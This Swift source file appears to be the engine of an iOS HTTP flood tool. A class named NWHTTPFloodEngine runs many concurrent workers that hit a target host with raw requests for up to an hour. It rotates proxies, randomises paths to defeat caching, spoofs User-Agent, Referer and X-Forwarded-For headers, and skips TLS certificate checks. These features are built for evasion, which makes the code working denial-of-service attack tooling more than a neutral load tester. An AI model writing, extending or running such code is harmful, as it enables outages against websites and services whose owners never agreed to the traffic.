import Foundation
import Network
import Security
import UIKit

struct NWFloodConfig {
    var host: String
    var port: UInt16
    var useTLS: Bool
    var method: String
    var path: String
    var hostHeader: String
    var headers: [String: String]
    var body: Data?
    var concurrency: Int
    var duration: TimeInterval
    var timeout: TimeInterval
    var randomizeHeaders: Bool
    var randomizePath: Bool
    var proxy: ProxyConfig? // YENİ: Proxy desteği
}

struct NWFloodStats: Equatable {
    var sent = 0
    var success = 0
    var failed = 0
    var bytes = 0
    var rps: Double = 0
    var activeConnections = 0
    var startedAt = Date()
}

struct NWFloodLogEntry: Identifiable {
    let id = UUID()
    let ts: Date
    let method: String
    let path: String
    let status: Int
    let ms: Int
    let bytes: Int
    let error: String?
    let proxy: String?
}

@MainActor
final class NWHTTPFloodEngine: ObservableObject {
    @Published private(set) var stats = NWFloodStats()
    @Published private(set) var running = false
    @Published private(set) var logs: [NWFloodLogEntry] = []
    @Published private(set) var series: [(Date, Double, Double)] = []

    private var workers: [Task<Void, Never>] = []
    private var ticker: Task<Void, Never>?
    private var deadline = Date()
    private var config: NWFloodConfig?

    private var proxyPool: ProxyPool? // YENİ

    private let stateLock = NSLock()
    private var sentC = 0
    private var okC = 0
    private var failC = 0
    private var bytesC = 0
    private var activeC = 0
    private var stopFlag = false
    private var logBuf: [NWFloodLogEntry] = []
    private var startedAt = Date()
    private var seriesBuf: [(Date, Double, Double)] = []

    private var bgObserver: NSObjectProtocol?
    private var idlePrev = false

    // YENİ: ProxyPool parametresi eklendi
    func start(config: NWFloodConfig, pool: ProxyPool? = nil) {
        guard !running else { return }
        let safeMax = DeviceCapability.maxNWSockets
        var cfg = config
        cfg.concurrency = max(1, min(config.concurrency, safeMax))

        self.config = cfg
        self.proxyPool = pool
        running = true
        startedAt = Date()
        stateLock.lock()
        sentC = 0; okC = 0; failC = 0; bytesC = 0; activeC = 0
        stopFlag = false; logBuf.removeAll(); seriesBuf.removeAll()
        stateLock.unlock()
        stats = NWFloodStats(startedAt: startedAt)
        logs = []; series = []

        deadline = Date().addingTimeInterval(max(1, min(cfg.duration, 3600)))

        idlePrev = UIApplication.shared.isIdleTimerDisabled
        UIApplication.shared.isIdleTimerDisabled = true
        bgObserver = NotificationCenter.default.addObserver(
            forName: UIApplication.didEnterBackgroundNotification,
            object: nil, queue: .main) { [weak self] _ in
                Task { @MainActor in self?.stop() }
            }

        for _ in 0..<cfg.concurrency {
            let t = Task.detached(priority: .high) { [weak self] in
                guard let self else { return }
                await self.workerLoop()
            }
            workers.append(t)
        }

        ticker = Task { [weak self] in
            while !Task.isCancelled {
                try? await Task.sleep(nanoseconds: 300_000_000) // Loglar daha hızlı aksın
                guard let self else { break }
                let alive = await self.running
                if !alive { break }
                await MainActor.run { self.tick() }
            }
        }
    }

    func stop() {
        guard running else { return }
        running = false
        stateLock.lock(); stopFlag = true; stateLock.unlock()
        workers.forEach { $0.cancel() }
        workers.removeAll()
        ticker?.cancel(); ticker = nil
        if let bg = bgObserver {
            NotificationCenter.default.removeObserver(bg); bgObserver = nil
        }
        UIApplication.shared.isIdleTimerDisabled = idlePrev
        tick()
    }

    private func tick() {
        stateLock.lock()
        let s = sentC; let ok = okC; let f = failC; let b = bytesC; let a = activeC
        let elapsed = max(0.001, Date().timeIntervalSince(startedAt))
        stateLock.unlock()

        var n = NWFloodStats(startedAt: startedAt)
        n.sent = s; n.success = ok; n.failed = f; n.bytes = b; n.activeConnections = a
        n.rps = Double(s) / elapsed
        stats = n

        let errRate = s > 0 ? Double(f) / Double(s) : 0
        seriesBuf.append((Date(), n.rps, errRate))
        if seriesBuf.count > 360 { seriesBuf.removeFirst(seriesBuf.count - 360) }
        series = seriesBuf

        stateLock.lock()
        logs = Array(logBuf.suffix(100))
        stateLock.unlock()
    }

    private func workerLoop() async {
        guard let cfg = config else { return }
        while !Task.isCancelled && Date() < deadline {
            stateLock.lock()
            let stopped = stopFlag
            stateLock.unlock()
            if stopped { return }

            var currentProxy: ProxyConfig? = nil
            if cfg.proxy != nil { // Eğer config'de proxy varsa
                 currentProxy = proxyPool?.next()
            }

            let t0 = Date()
            do {
                let result = try await performOne(cfg: cfg, proxy: currentProxy)
                let ms = Int(Date().timeIntervalSince(t0) * 1000)
                record(success: true, bytes: result.bytes, status: result.status,
                       ms: ms, path: result.path, method: cfg.method, error: nil, proxy: currentProxy)
                if let p = currentProxy { proxyPool?.reportSuccess(p, latencyMs: ms) }
            } catch {
                let ms = Int(Date().timeIntervalSince(t0) * 1000)
                record(success: false, bytes: 0, status: 0,
                       ms: ms, path: cfg.path, method: cfg.method,
                       error: classify(error), proxy: currentProxy)
                if let p = currentProxy { proxyPool?.reportFailure(p, hard: true) }
            }
        }
    }

    private struct OneResult { let bytes: Int; let status: Int; let path: String }

    private func performOne(cfg: NWFloodConfig, proxy: ProxyConfig?) async throws -> OneResult {
        var path = cfg.path
        if cfg.randomizePath {
            let sep = path.contains("?") ? "&" : "?"
            path = "\(path)\(sep)r=\(UUID().uuidString.prefix(8))"
        }

        var headers = cfg.headers
        if cfg.randomizeHeaders {
            let ua = RandomUA.next()
            headers["User-Agent"] = ua.ua
            headers["Accept"] = RandomAccept.next()
            headers["Accept-Language"] = RandomLang.next()
            headers["X-Forwarded-For"] = RandomIPS.next()
            headers["Referer"] = RandomReferer.next()
        }
        headers["Host"] = cfg.hostHeader
        headers["Connection"] = "close"

        // YENİ: Proxy varsa Absolute URI kullan (HTTP için)
        var req = ""
        if let proxy {
            // HTTP Proxy destekli ise
            if cfg.useTLS {
                 throw NSError(domain: "NW", code: -5, userInfo: [NSLocalizedDescriptionKey: "https-proxy-unsupported"])
            }
            let scheme = "http"
            req = "\(cfg.method) \(scheme)://\(cfg.hostHeader)\(path) HTTP/1.1\r\n"
            if let u = proxy.username, let p = proxy.password {
                let authStr = "\(u):\(p)"
                let base64 = Data(authStr.utf8).base64EncodedString()
                headers["Proxy-Authorization"] = "Basic \(base64)"
            }
        } else {
            req = "\(cfg.method) \(path) HTTP/1.1\r\n"
        }

        for (k, v) in headers { req += "\(k): \(v)\r\n" }
        if let body = cfg.body, cfg.method != "GET", cfg.method != "HEAD" {
            req += "Content-Length: \(body.count)\r\n\r\n"
            var data = req.data(using: .utf8) ?? Data()
            data.append(body)
            return try await sendRaw(cfg: cfg, data: data, path: path, proxy: proxy)
        } else {
            req += "\r\n"
            return try await sendRaw(cfg: cfg, data: req.data(using: .utf8) ?? Data(), path: path, proxy: proxy)
        }
    }

    private func sendRaw(cfg: NWFloodConfig, data: Data, path: String, proxy: ProxyConfig?) async throws -> OneResult {
        let params = NWParameters.tcp
        
        // Proxy bağlantısında TLS kullanmıyoruz (CONNECT gerekir)
        let connHost = proxy?.host ?? cfg.host
        let connPort = proxy != nil ? UInt16(proxy!.port) : cfg.port

        if proxy == nil && cfg.useTLS {
            let tls = NWProtocolTLS.Options()
            let sec = tls.securityProtocolOptions
            sec_protocol_options_set_tls_server_name(sec, cfg.host)
            sec_protocol_options_set_verify_block(sec, { _, _, complete in
                complete(true)
            }, DispatchQueue.global())
            params.defaultProtocolStack.applicationProtocols.insert(tls, at: 0)
        }
        if let tcpOpt = params.defaultProtocolStack.transportProtocol as? NWProtocolTCP.Options {
            tcpOpt.noDelay = true
            tcpOpt.connectionTimeout = Int(max(2, min(cfg.timeout, 3))) // Timeout düşürüldü
        }

        let conn = NWConnection(
            host: NWEndpoint.Host(connHost),
            port: NWEndpoint.Port(integerLiteral: connPort),
            using: params
        )

        stateLock.lock(); activeC += 1; stateLock.unlock()
        defer {
            stateLock.lock(); activeC = max(0, activeC - 1); stateLock.unlock()
            conn.cancel()
        }

        return try await withThrowingTaskGroup(of: OneResult.self) { group in
            group.addTask {
                try await withCheckedThrowingContinuation { (cont: CheckedContinuation<OneResult, Error>) in
                    var resolved = false
                    let resolver = NSLock()

                    func resolve(_ r: Result<OneResult, Error>) {
                        resolver.lock()
                        if resolved { resolver.unlock(); return }
                        resolved = true
                        resolver.unlock()
                        cont.resume(with: r)
                    }

                    conn.stateUpdateHandler = { state in
                        switch state {
                        case .ready:
                            conn.send(content: data, completion: .contentProcessed { err in
                                if let err {
                                    resolve(.failure(err)); return
                                }
                                Self.readHeaders(conn: conn) { status, bytes, err in
                                    if let err { resolve(.failure(err)) }
                                    else {
                                        resolve(.success(OneResult(bytes: bytes, status: status, path: path)))
                                    }
                                }
                            })
                        case .failed(let err):
                            resolve(.failure(err))
                        case .cancelled:
                            resolve(.failure(NSError(domain: "NW", code: -1,
                                                    userInfo: [NSLocalizedDescriptionKey: "cancelled"])))
                        default:
                            break
                        }
                    }
                    conn.start(queue: .global(qos: .userInitiated))

                    DispatchQueue.global().asyncAfter(deadline: .now() + cfg.timeout) {
                        resolve(.failure(NSError(domain: "NW", code: -2,
                                                 userInfo: [NSLocalizedDescriptionKey: "timeout"])))
                    }
                }
            }
            group.addTask {
                try await Task.sleep(nanoseconds: UInt64((cfg.timeout + 1) * 1_000_000_000))
                throw NSError(domain: "NW", code: -3,
                              userInfo: [NSLocalizedDescriptionKey: "outer timeout"])
            }
            let result = try await group.next()!
            group.cancelAll()
            return result
        }
    }

    private nonisolated static func readHeaders(conn: NWConnection,
                                                completion: @escaping (Int, Int, Error?) -> Void) {
        var buffer = Data()
        func readMore() {
            conn.receive(minimumIncompleteLength: 1, maximumLength: 4096) { data, _, isComplete, err in
                if let err { completion(0, buffer.count, err); return }
                if let data { buffer.append(data) }
                if buffer.range(of: Data("\r\n\r\n".utf8)) != nil || isComplete || buffer.count > 65_536 {
                    let status = Self.parseStatus(buffer)
                    completion(status, buffer.count, nil)
                } else {
                    readMore()
                }
            }
        }
        readMore()
    }

    private nonisolated static func parseStatus(_ data: Data) -> Int {
        guard let s = String(data: data.prefix(64), encoding: .utf8) else { return 0 }
        let parts = s.split(separator: " ", maxSplits: 2)
        if parts.count >= 2, let code = Int(parts[1]) { return code }
        return 0
    }

    private func classify(_ error: Error) -> String {
        let ns = error as NSError
        if ns.domain == "NW" {
            switch ns.code {
            case -1: return "cancelled"
            case -2, -3: return "timeout"
            default: return "nw:\(ns.code)"
            }
        }
        return ns.localizedDescription
    }

    private func record(success: Bool, bytes: Int, status: Int, ms: Int,
                        path: String, method: String, error: String?, proxy: ProxyConfig?) {
        stateLock.lock()
        if !stopFlag {
            sentC += 1
            if success && (200...399).contains(status) { okC += 1 } else { failC += 1 }
            bytesC += bytes
            logBuf.append(NWFloodLogEntry(ts: Date(), method: method, path: path,
                                          status: status, ms: ms, bytes: bytes, error: error, proxy: proxy?.maskedDisplay))
            if logBuf.count > 300 { logBuf.removeFirst(logBuf.count - 300) }
        }
        stateLock.unlock()
    }
}
